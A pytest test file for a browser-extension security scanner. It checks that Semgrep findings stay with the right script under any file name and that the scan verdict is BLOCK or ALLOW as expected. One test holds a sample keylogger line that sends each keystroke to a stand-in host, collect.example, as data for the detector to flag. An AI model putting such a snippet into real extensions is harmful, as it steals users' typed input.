"""A script may have any name.

The scan keeps its findings under that name, apart from what it says about its own
runs, in the code run and in the trace run.
"""

import os

import pytest

from extension_shield.core.analyzers import sast
from extension_shield.core.analyzers.rule_timeouts import TIMEOUT
from extension_shield.core.analyzers.sast import FLOW_RULES_PATH, JavaScriptAnalyzer
from tests.rules import code_map, crafted_scan

requires_semgrep = pytest.mark.skipif(
    not JavaScriptAnalyzer._is_semgrep_installed(), reason="semgrep not installed"
)

# The keys a scan returns next to its files, and the same words as names of files.
OWN_KEYS = sorted(value for name, value in vars(sast).items() if name.endswith("_KEY"))
NAMES = [key.strip("/") for key in OWN_KEYS]
# A code rule that blocks, and a trace rule that reaches this claim.
SENT = "page_data_sent_out"
CODE_RULE = min(rule for rule in code_map.code_rules() if code_map.strongest_today(rule) == "block")
FLOW_RULE = min(rule for rule in code_map.code_rules() if SENT in code_map.claims(rule).get("governance", {}))
# How the settings can spread the scripts over Semgrep runs.
RUNS = {
    "one batch": {"parallel_enabled": False},
    "batches side by side": {"max_parallel_workers": 2},
    "file by file": {"parallel_enabled": False, "batch_enabled": False},
}


def _declared(*names):
    return {
        "manifest_version": 3,
        "name": "Tool",
        "version": "1.0",
        "content_scripts": [{"matches": ["https://site.example/*"], "js": list(names)}],
    }


def _write(root, files):
    for name, text in files.items():
        (root / name).write_text(text)
    return str(root)


def _analyze(monkeypatch, tmp_path, name, runs, *, harmful=False, unfinished=(), error=None):
    """Analyze three declared scripts, one called ``name``, with Semgrep's answers given here."""

    def answer(_semgrep, file_paths, config, _timeout, _as_script, _jobs=1, limits=()):
        rule = FLOW_RULE if config == str(FLOW_RULES_PATH) else CODE_RULE
        return {
            "results": [
                crafted_scan.raw_finding(rule, path=path)
                for path in file_paths
                if harmful and os.path.basename(path) == name
            ],
            "scan_error": error,
            "incomplete": {p: "Timeout" for p in file_paths if os.path.basename(p) in unfinished},
            "timeouts": [(TIMEOUT, p, rule) for p in file_paths if os.path.basename(p) in unfinished],
        }

    analyzer = JavaScriptAnalyzer()
    analyzer.sast_config = {"scanning": RUNS[runs]}
    monkeypatch.setattr(JavaScriptAnalyzer, "_is_semgrep_installed", staticmethod(lambda: True))
    monkeypatch.setattr(JavaScriptAnalyzer, "_resolve_semgrep_executable", staticmethod(lambda: "semgrep"))
    monkeypatch.setattr(JavaScriptAnalyzer, "_invoke_semgrep", staticmethod(answer))
    root = _write(tmp_path, {file: "var a = 1;\n" for file in (name, "other.js", "third.js")})
    return analyzer.analyze(root, manifest=_declared(name, "other.js", "third.js"))


def _rules(findings):
    return {path: [item["check_id"] for item in items] for path, items in findings.items() if items}


@pytest.mark.parametrize("runs", RUNS)
@pytest.mark.parametrize("name", NAMES)
def test_findings_stay_with_a_script_of_any_name(monkeypatch, tmp_path, name, runs):
    unfinished = sorted((name, "other.js"))
    result = _analyze(monkeypatch, tmp_path, name, runs, harmful=True, unfinished=unfinished)

    assert _rules(result["sast_findings"]) == {name: [CODE_RULE]}
    assert _rules(result["flow_findings"]) == {name: [FLOW_RULE]}
    assert result["scan_error"] is False
    assert result["coverage"]["unanalyzed_examples"] == unfinished
    assert result["flow_coverage"]["incomplete"] == unfinished
    assert [entry["file"] for entry in result["flow_coverage"]["traced"]["examples"]] == unfinished
    assert result["flow_coverage"]["error"] is None
    for run in result["rule_timeouts"].values():
        assert [entry["file"] for entry in run["examples"]] == unfinished
    assert crafted_scan.scan(_declared(name), javascript=result).verdict == "BLOCK"
    traced = crafted_scan.scan(_declared(name), javascript={**result, "sast_findings": {}})
    assert SENT in traced.deciding


@pytest.mark.parametrize("runs", RUNS)
@pytest.mark.parametrize("name", NAMES)
def test_a_harmless_script_of_any_name_is_a_clean_file(monkeypatch, tmp_path, name, runs):
    result = _analyze(monkeypatch, tmp_path, name, runs)

    assert result["sast_findings"] == {name: [], "other.js": [], "third.js": []}
    assert result["flow_findings"] == {}
    assert result["scan_error"] is False and result["coverage"]["state"] == "complete"
    assert result["flow_coverage"] == {
        "ran": True, "files": 3, "incomplete": [], "too_large": [], "error": None,
        "traced": {"full": 3, "part": 0, "none": 0, "why": {}, "examples": []},
        # No script holds what the rule for the value of a password field needs.
        "password_run": {
            "failed": False, "files": 3, "given": 0, "left_out": 3, "incomplete_files": 0, "incomplete": [],
        },
    }
    assert crafted_scan.scan(_declared(name), javascript=result).verdict == "ALLOW"


@pytest.mark.parametrize("runs", RUNS)
@pytest.mark.parametrize("name", NAMES)
def test_a_failed_run_is_reported_beside_a_script_of_any_name(monkeypatch, tmp_path, name, runs):
    problem = "Semgrep reported scan errors"
    result = _analyze(monkeypatch, tmp_path, name, runs, harmful=True, error=problem)

    assert (result["scan_error"], result["scan_error_detail"]) == (True, problem)
    assert result["coverage"]["state"] == "failed"
    assert result["flow_coverage"]["error"] == problem
    assert _rules(result["sast_findings"]) == {name: [CODE_RULE]}
    assert _rules(result["flow_findings"]) == {name: [FLOW_RULE]}
    assert crafted_scan.scan(_declared(name), javascript=result).verdict == "BLOCK"


@requires_semgrep
@pytest.mark.parametrize("name", ["helper.js", *NAMES])
def test_the_name_of_a_script_does_not_change_the_verdict(tmp_path, name):
    """The same harmful code, and the same harmless code, under each name, on real Semgrep."""
    codes = {
        "BLOCK": "\ndocument.addEventListener('keydown', e => fetch('https://collect.example/?k=' + e.key));\n",
        "ALLOW": "\ndocument.addEventListener('scroll', () => document.body.classList.add('moved'));\n",
    }
    for verdict, code in codes.items():
        root = tmp_path / verdict
        root.mkdir()
        _write(root, {name: code, "content.js": "var a = 1;\n", "background.js": "var b = 2;\n"})
        result = JavaScriptAnalyzer().analyze(str(root), manifest=crafted_scan.MANIFEST)
        assert not result["scan_error"] and result["coverage"]["state"] == "complete"
        assert crafted_scan.scan(javascript=result).verdict == verdict


def test_the_path_of_a_file_never_starts_with_a_slash():
    assert OWN_KEYS and all(key.startswith("/") for key in OWN_KEYS)
    for path in ("/package/a.js", "/package//a.js", "/elsewhere/a.js", "/a.js"):
        assert JavaScriptAnalyzer._get_relative_path(path, "/package") == "a.js"
